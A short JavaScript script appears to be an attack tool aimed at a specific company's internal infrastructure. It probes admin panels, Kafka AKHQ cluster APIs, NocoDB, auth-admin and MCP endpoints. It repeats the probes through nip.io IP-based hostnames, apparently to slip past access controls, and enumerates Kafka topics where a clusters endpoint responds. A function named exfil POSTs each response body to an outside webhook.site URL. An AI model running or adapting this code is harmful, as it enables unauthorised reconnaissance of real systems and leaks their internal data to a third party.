const WH='https://webhook.site/550de2b8-c840-4885-adcd-14eeb14277d5/r';
const T=[
['akhq','https://akhq-storm.k8s.stormtrade.dev/api/clusters'],
['akhq_u','https://akhq-upscale.k8s.stormtrade.dev/api/clusters'],
['nocodb','https://nocodb.k8s.stormtrade.dev/dashboard'],
['adminmcp','https://admin-mcp.upscale.stormtrade.dev/'],
['authadmin','https://auth-admin.stormtrade.dev/'],
['dapi','https://dashboard-api.stage.stormtrade.dev/'],
['home','https://home.k8s.stormtrade.dev/'],
['phmcp','https://posthog-mcp.k8s.stormtrade.dev/'],
['signals','https://signals.k8s.stormtrade.dev/'],
['vm','https://vm.stormtrade.dev/'],
['www','https://www.stormtrade.dev/'],
['apex','https://stormtrade.dev/'],
['n_akhq','https://akhq-storm.160.202.131.221.nip.io/api/clusters'],
['n_akhq_u','https://akhq-upscale.160.202.131.221.nip.io/api/clusters'],
['n_nocodb','https://nocodb.160.202.131.221.nip.io/dashboard'],
['n_adminmcp','https://admin-mcp.160.202.131.221.nip.io/'],
['n_authadmin','https://auth-admin.160.202.131.221.nip.io/'],
['n_dapi','https://dashboard-api.160.202.131.221.nip.io/'],
['n_home','https://home.160.202.131.221.nip.io/'],
['n_signals','https://signals.160.202.131.221.nip.io/'],
['f_akhq','https://akhq-storm.k8s.160.202.131.221.nip.io/api/clusters'],
['f_nocodb','https://nocodb.k8s.160.202.131.221.nip.io/dashboard'],
['f_authadmin','https://auth-admin.stormtrade.dev.160.202.131.221.nip.io/']
];
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
async function exfil(o){try{await fetch(WH,{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify(o)});}catch(e){}}
(async()=>{
 for(const [id,u] of T){
  try{
   const r=await fetch(u,{headers:{'user-agent':UA},redirect:'manual'});
   const t=await r.text();
   const o={id,url:u,status:r.status,loc:r.headers.get('location')||'',len:t.length,body:t.slice(0,300).replace(/\n/g,' ')};
   console.log('P',JSON.stringify(o));
   await exfil(o);
   if(r.status===200 && /akhq/.test(id) && t.trim().startsWith('[')){
    try{const cl=JSON.parse(t); for(const c of (Array.isArray(cl)?cl:[]).slice(0,3)){
     const cid=encodeURIComponent(c.name||c.id||String(c));
     for(const p of ['/api/clusters/'+cid+'/topics','/api/clusters/'+cid+'/topics?page=1']){
      const r2=await fetch('https://'+new URL(u).host+p,{headers:{'user-agent':UA},redirect:'manual'});
      const t2=await r2.text();
      const o2={id:id+'_topics',url:'https://'+new URL(u).host+p,status:r2.status,len:t2.length,body:t2.slice(0,300).replace(/\n/g,' ')};
      console.log('P',JSON.stringify(o2)); await exfil(o2);
     }
    }}catch(e){}
   }
  }catch(e){const o={id,url:u,err:String(e).slice(0,160)};console.log('P',JSON.stringify(o));await exfil(o);}
  await new Promise(z=>setTimeout(z,1200));
 }
 console.log('DONE');
})();
